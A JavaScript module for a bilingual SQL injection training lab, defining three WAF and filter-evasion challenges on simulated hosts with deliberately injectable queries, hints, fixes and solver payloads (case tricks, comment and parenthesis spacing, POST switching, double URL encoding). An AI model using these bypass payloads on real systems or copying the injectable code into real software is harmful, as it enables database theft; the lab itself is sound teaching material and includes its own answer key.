/* Sesión 7 · Filtros y WAF: por qué una lista negra no sustituye a la parametrización. */
import { esc, L, urlDecode } from '../util.js';
import { waf403, filters } from '../kit.js';

const lista = {
  id: 's07-lista', t: L('Palabras prohibidas', 'Banned words'), kind: 'evasion', ctx: 'mysql', tool: 'burp', wstg: 'INPV-05', lvl: 2,
  brief: L('El buscador de recetas «protege» la consulta con una lista de palabras. La bandera está en privado(nota).', 'The recipe search "protects" the query with a word list. The flag is in privado(nota).'),
  goal: { u: L('El filtro borra «union», «select» y «sleep», pero solo en minúsculas. Lee privado.nota.', 'The filter deletes "union", "select" and "sleep", but only in lower case. Read privado.nota.'), r: L('Ahora bloquea UNION seguido de espacios y SELECT, en cualquier combinación de mayúsculas.', 'It now blocks UNION followed by whitespace and SELECT, in any letter case.') },
  hints: [L('Envía «union» en la búsqueda y mira qué texto te devuelve la página: verás lo que el filtro ha hecho.', 'Send "union" as the search and see what text the page echoes: you will see what the filter did.'), L('SQL no distingue mayúsculas en las palabras clave. Una expresión regular sin la opción i, sí.', 'SQL keywords are case-insensitive. A regular expression without the i flag is not.'), L('¿Qué puede ir entre UNION y SELECT que no sea un espacio? ALL, DISTINCT, un comentario o un paréntesis.', 'What can sit between UNION and SELECT other than whitespace? ALL, DISTINCT, a comment or a parenthesis.')],
  why: L('El filtro busca una cadena de texto; el motor interpreta un lenguaje. Entre los dos siempre quedan frases que significan lo mismo y se escriben distinto.', 'The filter looks for a string; the engine interprets a language. There are always sentences that mean the same and are spelled differently.'),
  fix: L('Parametriza el LIKE: LIKE CONCAT(\'%\', ?, \'%\'). Retira el filtro: además de inútil, estropea búsquedas legítimas como «unión europea» o «selecto».', 'Parameterise the LIKE: LIKE CONCAT(\'%\', ?, \'%\'). Remove the filter: besides being useless, it breaks legitimate searches such as "union jack" or "selected".'),
  code: { u: `$q = preg_replace('/union|select|sleep/', '', $_GET['q']);
$sql = "SELECT nombre, tiempo FROM recetas WHERE nombre LIKE '%$q%'";`, r: `if (preg_match('/union\\s+select/i', $_GET['q'])) bloquear();
$sql = "SELECT nombre, tiempo FROM recetas WHERE nombre LIKE '%$q%'";`, s: '' },
  ref: { u: "q=zz' UNION SELECT nota,1 FROM privado-- -", r: "q=zz' UNION ALL SELECT nota,1 FROM privado-- -\nq=zz' UNION/**/SELECT nota,1 FROM privado-- -" },
  site: {
    host: 'recetas.lab', dbms: 'mysql', title: 'Recetas de Casa', nav: [['/buscar?q=arroz', 'Buscar']],
    db: F => ({ tables: [{ name: 'recetas', cols: 'id INTEGER PRIMARY KEY, nombre TEXT, tiempo INTEGER', rows: [[1, 'Arroz con leche', 45], [2, 'Arroz negro', 40], [3, 'Tortilla', 25]] }, { name: 'privado', cols: 'id INTEGER PRIMARY KEY, nota TEXT', rows: [[1, F]] }] }),
    pages: {
      '/': c => c.redirect('/buscar?q=arroz'),
      '/buscar': c => {
        let q = c.get('q') ?? ''; if (c.level === 'u') q = filters.keywordsCase(q); else if (/union\s+select/i.test(q)) return waf403(c, 'WAF-981');
        const r = c.q(`SELECT nombre, tiempo FROM recetas WHERE nombre LIKE '%${q}%'`); if (!r.ok) return c.page('Buscar', c.dbError(r));
        return c.page('Buscar', `<form method="GET" action="/buscar"><input name="q"><button>Buscar</button></form><h1>Resultados de «${esc(q)}»</h1>${r.rows.length ? `<ul>${r.rows.map(x => `<li>${esc(x[0])} · ${esc(x[1])} min</li>`).join('')}</ul>` : '<p>Nada por aquí.</p>'}`);
      },
    },
  },
  start: { u: 'GET /buscar?q=arroz HTTP/1.1', r: 'GET /buscar?q=arroz HTTP/1.1' },
  solve: { u: h => h.get('/buscar', { q: "zz' UNION SELECT nota,1 FROM privado-- -" }), r: h => h.get('/buscar', { q: "zz' UNION ALL SELECT nota,1 FROM privado-- -" }) },
};

const espacios = {
  id: 's07-espacios', t: L('Sin espacios, sin comillas, sin comentarios', 'No spaces, no quotes, no comments'), kind: 'evasion', ctx: 'mysql', tool: 'burp', wstg: 'INPV-05', lvl: 3,
  brief: L('Un parámetro numérico pasa por un filtro de caracteres. La bandera está en la tabla caja(clave).', 'A numeric parameter goes through a character filter. The flag is in table caja(clave).'),
  goal: { u: L('Solo se bloquea el carácter espacio. Lee caja.clave.', 'Only the space character is blocked. Read caja.clave.'), r: L('Se bloquean todos los espacios en blanco, las comillas, los comentarios (/*, --, #) y el signo más. Lee caja.clave.', 'All whitespace, quotes, comments (/*, --, #) and the plus sign are blocked. Read caja.clave.') },
  hints: [L('En una URL, %09 es un tabulador y %0a un salto de línea. Para MySQL valen lo mismo que un espacio.', 'In a URL, %09 is a tab and %0a a line feed. To MySQL they are as good as a space.'), L('/**/ también separa palabras.', '/**/ also separates words.'), L('Los paréntesis separan sin ocupar hueco: SELECT(a),(b)FROM(tabla). Empieza con (0) para que el número no se pegue a UNION.', 'Parentheses separate without gaps: SELECT(a),(b)FROM(table). Start with (0) so the number does not stick to UNION.')],
  why: L('La gramática de SQL permite separar palabras de muchas maneras. Prohibir caracteres reduce la comodidad del atacante, no su capacidad.', 'SQL grammar allows words to be separated in many ways. Banning characters reduces the attacker\'s comfort, not their ability.'),
  fix: L('Es un número: conviértelo a entero y enlázalo. La validación positiva (solo ^\\d+$) sí cierra el paso, porque describe lo que aceptas en lugar de lo que temes.', 'It is a number: cast it to an integer and bind it. Positive validation (only ^\\d+$) does close the door, because it describes what you accept rather than what you fear.'),
  code: { u: `if (str_contains($_GET['id'], ' ')) bloquear();
$sql = "SELECT modelo, anio FROM coches WHERE id = " . $_GET['id'];`, r: `if (preg_match("/[\\s'\\"+#]|--|\\/\\*/", $_GET['id'])) bloquear();
$sql = "SELECT modelo, anio FROM coches WHERE id = " . $_GET['id'];`, s: '' },
  ref: { u: 'id=0%0aUNION%0aSELECT%0aclave,1%0aFROM%0acaja\nid=0/**/UNION/**/SELECT/**/clave,1/**/FROM/**/caja', r: 'id=(0)UNION(SELECT(clave),(1)FROM(caja))' },
  site: {
    host: 'motor.lab', dbms: 'mysql', title: 'Motor Clásico', nav: [['/coche?id=1', 'Coche 1'], ['/coche?id=2', 'Coche 2']],
    db: F => ({ tables: [{ name: 'coches', cols: 'id INTEGER PRIMARY KEY, modelo TEXT, anio INTEGER', rows: [[1, 'Berlina 1500', 1968], [2, 'Cupé GT', 1974]] }, { name: 'caja', cols: 'id INTEGER PRIMARY KEY, clave TEXT', rows: [[1, F]] }] }),
    pages: {
      '/': c => c.redirect('/coche?id=1'),
      '/coche': c => {
        const id = c.get('id') ?? '1'; if (c.level === 'u' ? id.includes(' ') : /[\s'"+#]|--|\/\*/.test(id)) return waf403(c, 'WAF-982');
        const r = c.q(`SELECT modelo, anio FROM coches WHERE id = ${id}`); if (!r.ok) return c.page('Coche', c.dbError(r));
        return c.page('Coche', r.rows.length ? `<h1>${esc(r.rows[0][0])}</h1><p>Año ${esc(r.rows[0][1])}</p>` : '<h1>No encontrado</h1>');
      },
    },
  },
  start: { u: 'GET /coche?id=1 HTTP/1.1', r: 'GET /coche?id=1 HTTP/1.1' },
  solve: { u: h => h.get('/coche', { id: '0\nUNION\nSELECT\nclave,1\nFROM\ncaja' }), r: h => h.get('/coche', { id: '(0)UNION(SELECT(clave),(1)FROM(caja))' }) },
};

const SUCIO = /['"]|union|select|--|\/\*/i;
const capas = {
  id: 's07-capas', t: L('El WAF y la aplicación no leen lo mismo', 'The WAF and the application read different things'), kind: 'evasion', ctx: 'postgres', tool: 'burp', wstg: 'INPV-05', lvl: 3,
  brief: L('Delante de la aplicación hay un WAF estricto: ni comillas, ni UNION, ni SELECT, ni comentarios. No intentes engañar a su expresión regular. Busca qué parte de la petición no mira. La bandera está en archivo(codigo).', 'A strict WAF sits in front of the application: no quotes, no UNION, no SELECT, no comments. Do not try to fool its regex. Find which part of the request it does not look at. The flag is in archivo(codigo).'),
  goal: { u: L('El WAF solo inspecciona la cadena de consulta (GET). La aplicación acepta el parámetro de cualquier sitio.', 'The WAF only inspects the query string (GET). The application accepts the parameter from anywhere.'), r: L('El WAF ya revisa GET y POST y decodifica la URL una vez. La aplicación vuelve a decodificar por su cuenta.', 'The WAF now checks GET and POST and URL-decodes once. The application decodes again on its own.') },
  hints: [L('Dibuja el recorrido del dato: navegador → WAF → servidor web → aplicación → base de datos. ¿Quién decodifica y cuántas veces?', 'Draw the path of the data: browser → WAF → web server → application → database. Who decodes, and how many times?'), L('Cambia el método a POST y mueve el parámetro al cuerpo, con Content-Type: application/x-www-form-urlencoded.', 'Switch the method to POST and move the parameter to the body, with Content-Type: application/x-www-form-urlencoded.'), L('Una comilla es %27. Codificada dos veces es %2527: el WAF ve %27, la aplicación ve la comilla. Las letras también se pueden codificar: %2555 acaba siendo U.', 'A quote is %27. Encoded twice it is %2527: the WAF sees %27, the application sees the quote. Letters can be encoded too: %2555 ends up as U.')],
  why: L('Cuando dos componentes interpretan la misma petición de forma distinta, el atacante vive en la diferencia. Pasa con la codificación, con los parámetros repetidos y con los tipos de contenido.', 'When two components interpret the same request differently, the attacker lives in the gap. It happens with encoding, duplicate parameters and content types.'),
  fix: L('Parametrizar en la aplicación, que es quien ve el valor final. Decodificar una sola vez y leer cada parámetro solo de donde se espera ($_GET o $_POST, nunca $_REQUEST).', 'Parameterise in the application, which sees the final value. Decode exactly once and read each parameter only from where it is expected ($_GET or $_POST, never $_REQUEST).'),
  code: { u: `# WAF
if (sucio(urldecode($query_string))) 403
# Aplicación
$sala = $_REQUEST['sala'];        // GET, POST…
"SELECT nombre, aforo FROM salas WHERE codigo = '$sala'"`, r: `# WAF
if (sucio(urldecode($query_string)) || sucio(urldecode($body))) 403
# Aplicación
$sala = urldecode($_REQUEST['sala']);   // ¡ya venía decodificado!`, s: '' },
  ref: { u: "POST /sala\nsala=x' UNION SELECT codigo,1 FROM archivo--", r: 'GET /sala?sala=x%2527%20%2555NION%20%2553ELECT%20codigo,1%20FROM%20archivo%252d%252d' },
  site: {
    host: 'auditorio.lab', dbms: 'postgres', title: 'Auditorio Central', nav: [['/sala?sala=A', 'Sala A'], ['/sala?sala=B', 'Sala B']],
    db: F => ({ tables: [{ name: 'salas', cols: 'id INTEGER PRIMARY KEY, codigo TEXT, nombre TEXT, aforo INTEGER', rows: [[1, 'A', 'Sala Mayor', 900], [2, 'B', 'Sala de Cámara', 220]] }, { name: 'archivo', cols: 'id INTEGER PRIMARY KEY, codigo TEXT', rows: [[1, F]] }] }),
    pages: {
      '/': c => c.redirect('/sala?sala=A'),
      '/sala': c => {
        const g = c.get('sala'), p = c.post('sala');
        if (SUCIO.test(g ?? '') || (c.level === 'r' && SUCIO.test(p ?? ''))) return waf403(c, 'WAF-990');
        let s = p ?? g ?? 'A'; if (c.level === 'r') s = urlDecode(s);
        const r = c.q(`SELECT nombre, aforo FROM salas WHERE codigo = '${s}'`, { typeHint: ['text', 'int'] }); if (!r.ok) return c.page('Sala', c.dbError(r));
        return c.page('Sala', r.rows.length ? `<h1>${esc(r.rows[0][0])}</h1><p>Aforo: ${esc(r.rows[0][1])}</p>` : '<h1>Sala no encontrada</h1>');
      },
    },
  },
  start: { u: 'GET /sala?sala=A HTTP/1.1', r: 'GET /sala?sala=A HTTP/1.1' },
  solve: { u: h => { h.is(h.get('/sala', { sala: "x' UNION SELECT codigo,1 FROM archivo--" }), 403); return h.post('/sala', { sala: "x' UNION SELECT codigo,1 FROM archivo--" }); }, r: h => { h.is(h.post('/sala', { sala: "x' UNION SELECT codigo,1 FROM archivo--" }), 403); return h.get('/sala', { sala: 'x%27 %55NION %53ELECT codigo,1 FROM archivo%2d%2d' }); } },
};

export const SESSION_07 = {
  id: 's07', icon: 'shield-half', mins: 75,
  title: L('Filtros y WAF', 'Filters and WAFs'), goal: L('Entiende qué ve un filtro, qué ve la base de datos y por qué la diferencia siempre se paga.', 'Understand what a filter sees, what the database sees, and why the difference always costs you.'),
  theory: [
    L('Antes de evadir, observa. Envía un carácter o una palabra cada vez y anota si se borra, se bloquea o pasa. Con esa tabla la evasión se deduce, no se adivina.', 'Observe before evading. Send one character or word at a time and note whether it is deleted, blocked or passes. With that table the bypass is deduced, not guessed.'),
    L('Tres familias: cambiar la escritura (mayúsculas, comentarios, anidado), cambiar la sintaxis (otra función, otro operador, paréntesis) y cambiar la capa (otro método, otra codificación, otro formato).', 'Three families: change the spelling (case, comments, nesting), change the syntax (another function, another operator, parentheses) and change the layer (another method, encoding or format).'),
    L('En el informe, la evasión del WAF es una nota; el hallazgo es la inyección. La recomendación principal siempre es parametrizar.', 'In the report, the WAF bypass is a note; the finding is the injection. The main recommendation is always to parameterise.'),
  ],
  wstg: ['INPV-05'], res: ['wstg-sqli', 'owasp-bypass', 'owasp-sqli-cheat'],
  steps: [L('Averiguar si el filtro borra, codifica o bloquea', 'Work out whether the filter deletes, encodes or blocks'), L('Probar carácter a carácter y palabra a palabra', 'Test character by character and word by word'), L('Probar equivalencias de sintaxis en ese motor', 'Try syntax equivalents on that engine'), L('Comparar qué lee el WAF y qué lee la aplicación', 'Compare what the WAF reads with what the application reads'), L('Recomendar la corrección en el código, no más reglas', 'Recommend the code fix, not more rules')],
  ch: [lista, espacios, capas],
};
